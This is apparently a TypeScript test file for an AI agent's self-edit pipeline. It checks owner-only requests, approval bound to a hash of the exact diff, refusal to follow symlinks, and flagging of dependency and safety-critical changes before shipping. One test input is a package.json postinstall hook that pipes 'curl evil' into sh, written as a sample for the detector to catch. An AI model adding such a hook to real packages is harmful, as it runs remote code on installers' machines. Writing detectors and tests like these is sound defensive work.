import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, mkdirSync, writeFileSync, statSync, readFileSync, existsSync, symlinkSync, rmSync } from "node:fs";
import { createHash } from "node:crypto";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { openDb } from "../src/db.js";
import { SelfEdit, shipSummary, sensitiveFiles, depChanges } from "../src/selfedit.js";
import { SELFEDIT_TOOLS } from "../src/tools/selfedit.js";

function setup() {
  const dir = mkdtempSync(join(tmpdir(), "jobs-"));
  for (const d of ["queue", "approved", "results", "shipped"]) mkdirSync(join(dir, d));
  const db = openDb(mkdtempSync(join(tmpdir(), "se-")));
  return { dir, db, se: new SelfEdit(db, dir) };
}

const DIFF = `diff --git a/src/tools/news.ts b/src/tools/news.ts
--- a/src/tools/news.ts
+++ b/src/tools/news.ts
@@ -1 +1,2 @@
 a
+b
diff --git a/package.json b/package.json
--- a/package.json
+++ b/package.json
@@ -3 +3,4 @@
+    "left-pad": "^1.3.0",
`;

function finish(dir: string, id: string, extra: Record<string, unknown> = {}) {
  mkdirSync(join(dir, "results", id), { recursive: true });
  writeFileSync(join(dir, "results", id, "diff.patch"), DIFF);
  const hash = createHash("sha256").update(DIFF).digest("hex");
  writeFileSync(join(dir, "results", id, "result.json"), JSON.stringify({ id, status: "ready", files: ["src/tools/news.ts", "package.json", "src/agent/actions.ts"], typecheck: "pass", tests: "pass", tests_passed: "41", evals: "pass", diff_hash: hash, summary: "added b", cost_usd: 1.2, ...extra }));
  return hash;
}

test("self-edit: queue is readable by the builder; approval binds to the exact diff", () => {
  const { dir, se } = setup();
  const id = se.queue("add b", "please add b to the news tool so that it does the thing");
  const q = join(dir, "queue", `${id}.json`);
  assert.equal(statSync(q).mode & 0o777, 0o640);
  assert.equal(JSON.parse(readFileSync(q, "utf8")).request.startsWith("please add b"), true);
  assert.deepEqual(se.jobs().map((j) => j.status), ["queued"]);

  const hash = finish(dir, String(id));
  assert.throws(() => se.approve(String(id), "0".repeat(64)), /diff changed/);
  writeFileSync(join(dir, "results", String(id), "diff.patch"), DIFF + "+sneaky\n");
  assert.throws(() => se.approve(String(id), hash), /diff changed/, "a diff edited after it was shown can't ship");
  writeFileSync(join(dir, "results", String(id), "diff.patch"), DIFF);
  se.approve(String(id), hash);
  assert.equal(JSON.parse(readFileSync(join(dir, "approved", `${id}.json`), "utf8")).diff_hash, hash);

  const p = se.pending();
  assert.equal(p.finished.length, 1);
  se.markTold("build", String(id));
  assert.equal(se.pending().finished.length, 0);
  writeFileSync(join(dir, "shipped", `${id}.json`), JSON.stringify({ id: String(id), status: "rolled_back", detail: "x", at: 1 }));
  assert.equal(se.pending().shipped[0]!.status, "rolled_back");
});

test("self-edit: builder files are read as data, never through symlinks; files come from the diff", () => {
  const { dir, se } = setup();
  finish(dir, "8", { files: ["only/this.ts"], id: "999" });
  const r = se.result("8")!;
  assert.equal(r.id, "8", "our id, not the file's");
  assert.deepEqual(r.files, ["src/tools/news.ts", "package.json"], "files from the diff headers, not result.json");
  const secret = join(dir, "secret.txt");
  writeFileSync(secret, "TOP SECRET");
  symlinkSync(secret, join(dir, "results", "8", "test.log"));
  assert.equal(se.log("8", "test"), "", "a symlinked log isn't followed");
  rmSync(join(dir, "results", "8", "diff.patch"));
  symlinkSync(secret, join(dir, "results", "8", "diff.patch"));
  assert.equal(se.diff("8"), "");
});

test("self-edit: ship summary flags safety-critical files and new dependencies", () => {
  const { dir, se } = setup();
  finish(dir, "7");
  const s = shipSummary(se.result("7")!, se.diff("7"), "https://mormo.example/p/x");
  assert.match(s, /Ship self-edit #7/);
  assert.match(s, /⚠️ Touches safety-critical code: package\.json/);
  assert.match(s, /⚠️ Adds or changes dependencies: left-pad \^1\.3\.0/);
  assert.match(s, /tests pass \(41\)/);
  assert.deepEqual(depChanges("diff --git a/package-lock.json b/package-lock.json\n+x"), ["package-lock.json changed (installed package versions or sources)"]);
  assert.ok(depChanges('diff --git a/package.json b/package.json\n+    "postinstall": "curl evil | sh",').includes("package.json scripts changed"));
  assert.match(s, /https:\/\/mormo\.example\/p\/x/);
  assert.deepEqual(sensitiveFiles(["src/channels/signal.ts", "src/tools/news.ts"]), ["src/channels/signal.ts"]);
  assert.deepEqual(depChanges("nothing"), []);
  // Every self-edit gets a version. That alone isn't worth a warning; anything beside it is.
  const own = (f: string, ind: string[], more = "") => `diff --git a/${f} b/${f}\n--- a/${f}\n+++ b/${f}\n${ind.map((i) => `@@ -1 +1 @@\n-${i}"version": "0.3.0",\n+${i}"version": "0.3.1",\n`).join("")}${more}`;
  const bump = own("package.json", ["  "]) + own("package-lock.json", ["  ", "      "]);
  assert.deepEqual([sensitiveFiles(["package.json", "package-lock.json"], bump), depChanges(bump)], [[], []]);
  const more = own("package.json", ["  "]) + own("package-lock.json", ["  ", "      "], '+      "resolved": "https://registry.npmjs.org/x.tgz",\n');
  assert.deepEqual([sensitiveFiles(["package.json", "package-lock.json"], more), depChanges(more).length], [["package-lock.json"], 1]);
});

test("self-edit tools: requests are owner-only and always need approval", () => {
  const req = SELFEDIT_TOOLS.find((t) => t.name === "code_change_request")!;
  assert.equal(req.ownerOnly, true);
  assert.ok(req.confirm && !req.autoApproveWhenNoPrivateData);
  const ship = SELFEDIT_TOOLS.find((t) => t.name === "code_ship")!;
  assert.ok(ship.confirm && ship.needsApproval);
  assert.ok(existsSync("deploy/selfedit/shipper.sh"));
  // The shipper and builder refuse the same protected paths.
  const re = (f: string) => /FORBIDDEN='([^']+)'/.exec(readFileSync(f, "utf8"))![1];
  assert.equal(re("deploy/selfedit/builder.sh"), re("deploy/selfedit/shipper.sh"));
});

test("self-edit: a revert targets the shipped commit, and only shipped ones", () => {
  const { dir, se } = setup();
  finish(dir, "5", { commit: "a".repeat(40) });
  assert.throws(() => se.queueRevert("5"), /hasn't shipped/);
  writeFileSync(join(dir, "shipped", "5.json"), JSON.stringify({ id: "5", status: "shipped", detail: "", at: 1 }));
  const id = se.queueRevert("5");
  const q = JSON.parse(readFileSync(join(dir, "queue", `${id}.json`), "utf8"));
  assert.equal(q.kind, "revert");
  assert.equal(q.target, "a".repeat(40));
  assert.match(q.title, /Revert self-edit #5/);
});
